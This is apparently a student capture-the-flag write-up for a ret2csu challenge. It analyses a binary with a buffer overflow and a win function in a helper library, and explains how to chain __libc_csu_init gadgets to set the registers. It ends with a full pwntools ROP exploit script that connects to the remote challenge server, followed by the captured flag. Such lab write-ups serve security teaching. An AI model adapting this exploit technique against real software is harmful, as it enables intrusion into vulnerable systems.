![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/f4f71408-0c3d-45f9-95b1-b330eaf7a35e)

## Planning the exploit

As always, let's run the program and see what's going on.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/73b96bea-d2b9-44fd-8a50-f9e0d34ce13c)

Seems the author of this program is a fan of mediocre music.  Not a good sign.  With no obvious handouts in the output, we'll open up Binary Ninja.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/e3a8e411-4efc-437b-be04-74edf56988ad)

Looks like a pretty standard buffer overflow.  There's even a `win` function in the symbol table!

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/137475f6-ce08-4bb2-b7e4-3152669bfaf4)

Hmm... `win` is an external function.  Since there's no `win` in libc as far as I'm aware, it must be in `libhelper.so`.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/42015fb2-fd57-456e-875c-cb407805dacf)

Our win condition is indeed here, but the function parameters need to satisfy some specific values.  Not only that, but the calling convention has been moved around.

The conditions that need to be satisfied before returning to `win` are as follows:

```
rdi = 0xbe
rsi = 0xb01d
rdx = 0xface
r12 = 0xbad
r13 = 0xd0
r14 = 0xc4a53
```

Ok, no problem.  We have a pretty big overflow, we can just find some ROP gadgets to populate these registers... is what I would like to say, but upon closer inspection it seems we don't have enough singleton gadgets to chain together.  *However*, all hope is not lost.  This binary was compiled with an old version of libc, and contains the `__libc_csu_init` function.  This is very good for us.  Let's take a look.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/c14944c2-24dc-4826-8026-87c77e39d9eb)

We're only looking at the lower half of this function since that's where all of the interesting instructions are.  That sequence of pops at the bottom looks pretty useful, but it doesn't let us modify `rdi`, `rsi` or `rdx`.  Thankfully, we're super cool hackers and don't have to obey the "traffic laws" of the function.

If we start at `pop rbx`, then return to `mov rdx, r15`, we can populate `rdx`, `rsi`, and `edi`.  "But Curtice!!" I hear you complain, "Then `r15`, `r14`, and `r13` will be equal to `rdx`, `rsi`, and `edi` respectively!! and `edi` is not the same as `rdi`!!1!"  Hush, I say.  I shall debunk your arguments one by one.

As I said before, we are hackers.  We obey no man.  We create our own rules.  Except this time, we actually want to obey the traffic laws because if we let the program flow continue as intended after returning to that `mov` instruction, we will run through all of the pops again.  Also, `edi` is just a fancy name for the lower 32 bits of `rdi`.

"But there's another problem, Curtice!  Look at that `call` instruction!  You can't possibily call a function without messing up the registers!"

This is what I have to say about that:

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/589ada4b-0567-4d78-9ee6-3f72496f7814)

There is a convenient function in most binaries that literally does nothing.  It's name is `_fini`.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/b4a73134-3da3-4a7e-8696-9c0b1cc00223)

But the `call` is actually dereferencing a pointer.  If only there were a pointer to this function somewhere... Oh wait.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/2a3b7764-945f-4817-a26b-3d1190b26804)

We can give this address to the `call` and effectively do nothing, thus allowing us to continue until the end of the function.

## Writing the exploit

Nothing crazy needs to happen here.  Just some basic ROP.

```py
#!/usr/bin/env python3

from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
e = ELF(args.BIN)

if args.LIBC:
    libc = ELF(args.LIBC)
else:
    libc = e.libc

r = ROP([e, libc])

gs = '''
b *0x40095a
continue
'''

RHOST = ''
RPORT = ''

def start():
    if args.GDB:
        return gdb.debug(e.path, gdbscript=gs)
    elif args.REMOTE:
        return remote("cse4850-ret2csu-1.chals.io", 443, ssl=True, sni="cse4850-ret2csu-1.chals.io")
    else:
        return process(e.path)
p = start()

# Fun stuff goes here
chain = cyclic(72)
chain += p64(0x40095a) # csu pops
chain += p64(0) # rbx
chain += p64(1) # rbp
chain += p64(0x600e48) # r12
chain += p64(0x1337) # r13 -> edi
chain += p64(0xb01d) # r14 -> rsi
chain += p64(0xface) # r15 -> rdx
chain += p64(0x400940) # csu call
chain += p64(0) # lost to the void
chain += p64(0) # rbx
chain += p64(0) # rbp)
chain += p64(0xbad) # r12
chain += p64(0xd0) # r13
chain += p64(0xc4a53) # r14
chain += p64(0) # r15
chain += p64(0x400963) # pop rdi; ret;
chain += p64(0xbe) # rdi
chain += p64(e.sym['win'])

p.sendline(chain)

p.interactive()
```

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/eaa91fd9-d92d-45f3-aed5-ad573909b6c1)

**flag{h3artBr3akers_g0nna_Br3ak}**
